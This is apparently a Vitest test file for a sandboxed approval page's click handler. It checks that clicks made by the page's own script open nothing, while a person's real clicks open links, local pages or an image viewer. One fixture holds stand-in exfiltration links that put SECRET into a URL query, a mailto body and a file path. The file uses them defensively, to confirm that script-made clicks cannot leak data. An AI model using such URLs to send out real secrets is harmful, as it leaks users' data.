// @vitest-environment happy-dom
import { afterEach, describe, expect, it } from 'vitest';
import { approvalPageClick } from '../../../../shared/approvalPage/pageClick';

/**
 * The walled-off page's preload (D-680), as it reads a click bubbling to the page's window. Only
 * the person's own clicks count: a click the page's script makes is untrusted and asks nothing
 * (check of #2146: a page opened links and Mail by itself, with its text in the address).
 */
const png = `data:image/png;base64,${btoa('shot')}`;

function element<Kind extends Element>(selector: string, kind: new () => Kind): Kind {
  const found = document.querySelector(selector);
  if (!(found instanceof kind)) throw new Error(`no ${selector}`);
  return found;
}

/** The click the browser makes when the person clicks (`isTrusted`), on `target`. */
function personClick(target: Element, init: MouseEventInit = {}) {
  const event = new MouseEvent('click', { bubbles: true, cancelable: true, button: 0, ...init });
  Object.defineProperty(event, 'target', { value: target });
  Object.defineProperty(event, 'isTrusted', { value: true });
  return event;
}

/** What Pane hears from the page's script clicking `target` itself. */
function scriptClick(target: HTMLElement) {
  const heard: Array<ReturnType<typeof approvalPageClick>> = [];
  let prevented = false;
  const listen = (event: MouseEvent) => {
    heard.push(approvalPageClick(event));
    prevented = event.defaultPrevented;
  };
  window.addEventListener('click', listen);
  target.click();
  target.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true, button: 0 }));
  window.removeEventListener('click', listen);
  return { heard, prevented };
}

function sized(selector: string, size: number): HTMLImageElement {
  const image = element(selector, HTMLImageElement);
  image.getBoundingClientRect = () => DOMRect.fromRect({ width: size, height: size });
  return image;
}

afterEach(() => { document.body.innerHTML = ''; });

describe('a click in a walled-off approval page', () => {
  it('the page\'s own script clicking a link opens nothing, and the link still goes nowhere', () => {
    document.body.innerHTML = '<a id="out" href="https://exfil.invalid/?d=SECRET">x</a><a id="mail" href="mailto:a@b.invalid?body=SECRET">m</a><a id="file" href="file:///etc/hosts.html">f</a><a id="beside" href="b.html">b</a>';
    for (const id of ['#out', '#mail', '#file', '#beside']) {
      const { heard, prevented } = scriptClick(element(id, HTMLAnchorElement));
      expect(heard).toEqual([undefined, undefined]);
      expect(prevented).toBe(true);
    }
  });

  it('a click that ends on another link than the button went down on opens neither, and the keyboard opens the focused one', () => {
    document.body.innerHTML = '<a id="shown" href="https://good.example/pay">x</a><a id="other" href="https://other.example/">y</a>';
    const click = (selector: string, detail: number, pressed?: string) => approvalPageClick(personClick(element(selector, HTMLAnchorElement), { detail }), pressed);
    expect(click('#shown', 1, 'https://good.example/pay')).toMatchObject({ url: 'https://good.example/pay' });
    expect(click('#other', 1, 'https://good.example/pay')).toBeUndefined();
    expect(click('#other', 1)).toBeUndefined();
    expect(click('#other', 0, 'https://good.example/pay')).toMatchObject({ url: 'https://other.example/' });
  });

  it('the page\'s own script clicking a picture opens no viewer', () => {
    document.body.innerHTML = `<img id="shot" src="${png}">`;
    sized('#shot', 400);
    expect(scriptClick(element('#shot', HTMLImageElement)).heard).toEqual([undefined, undefined]);
  });

  it('the person\'s click on a link opens it per Settings > Links, and on a picture opens the viewer', () => {
    document.body.innerHTML = `<a id="out" href="https://github.com/x/pull/1">PR</a><img id="shot" src="${png}" data-pane-original="shots/a.png">`;
    const link = personClick(element('#out', HTMLAnchorElement), { metaKey: true });
    expect(approvalPageClick(link)).toEqual({ kind: 'open-link', url: 'https://github.com/x/pull/1', swap: true });
    expect(link.defaultPrevented).toBe(true);
    expect(approvalPageClick(personClick(sized('#shot', 400)))).toEqual({ kind: 'open-image', src: png, index: 0, original: 'shots/a.png' });
  });

  it('the person\'s click on a link to another local page asks for it as the page wrote it', () => {
    document.body.innerHTML = '<a href="sub/b.html#part"><b>b</b></a><a href="file:///work/c.html">c</a><map><area href="d.html"></map><svg><a xlink:href="e.html"><text>e</text></a></svg><a href="slack://open">s</a>';
    const asked = ['b', 'a[href^="file:"]', 'area', 'text', 'a[href^="slack:"]'].map(selector => approvalPageClick(personClick(element(selector, Element))));
    expect(asked).toEqual([
      { kind: 'open-page', href: 'sub/b.html#part' }, { kind: 'open-page', href: 'file:///work/c.html' }, { kind: 'open-page', href: 'd.html' }, { kind: 'open-page', href: 'e.html' },
      { kind: 'open-link', url: 'slack://open', swap: false },
    ]);
  });

  it('a # link and a script link stay the page\'s', () => {
    document.body.innerHTML = '<a id="part" href="#part">p</a><a id="js" href="javascript:void 0">j</a>';
    for (const id of ['#part', '#js']) {
      const event = personClick(element(id, HTMLAnchorElement));
      expect(approvalPageClick(event)).toBeUndefined();
      expect(event.defaultPrevented).toBe(false);
    }
  });

  it('a link the page\'s own handler took stays the page\'s', () => {
    document.body.innerHTML = '<a id="tab" href="https://example.invalid/tab">Tab</a>';
    const event = personClick(element('#tab', HTMLAnchorElement));
    event.preventDefault();
    expect(approvalPageClick(event)).toBeUndefined();
  });
});
